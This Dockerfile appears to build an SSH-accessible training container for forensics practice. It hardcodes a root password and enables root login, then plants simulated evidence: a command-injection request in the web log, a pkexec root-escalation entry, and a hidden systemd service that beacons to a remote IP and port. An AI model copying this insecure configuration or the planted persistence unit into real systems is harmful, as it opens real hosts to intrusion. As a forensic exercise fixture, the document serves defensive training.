FROM alpine:3.20

RUN apk add --no-cache openssh-server bash && \
    ssh-keygen -A && \
    echo "root:witcher-demo" | chpasswd && \
    sed -i 's/#PermitRootLogin.*/PermitRootLogin yes/' /etc/ssh/sshd_config && \
    mkdir -p /var/log/nginx /etc/systemd/system

# Seed safe read-only forensic simulation artifacts for zero-drop SSH testing
RUN printf '172.16.0.99 - - [23/Dec/2026:02:09:11 +0000] "GET /wp-login.php HTTP/1.1" 404 162\n185.220.101.44 - - [23/Dec/2026:02:11:04 +0000] "POST /cgi-bin/..%%2fsh?cmd=id HTTP/1.1" 200 541\n' > /var/log/nginx/access.log && \
    printf '2026-12-23T02:14:09Z demo-target pkexec[4905]: uid=33 euid=0 ruid=33\n2026-12-23T02:14:10Z demo-target pkexec[4905]: executing /bin/bash as root\n' > /var/log/auth.log && \
    printf '[Service]\nExecStart=/tmp/.x --beacon 185.220.101.44:4444\n' > /etc/systemd/system/helper.service && \
    : > /var/log/btmp

EXPOSE 22
CMD ["/usr/sbin/sshd", "-D"]
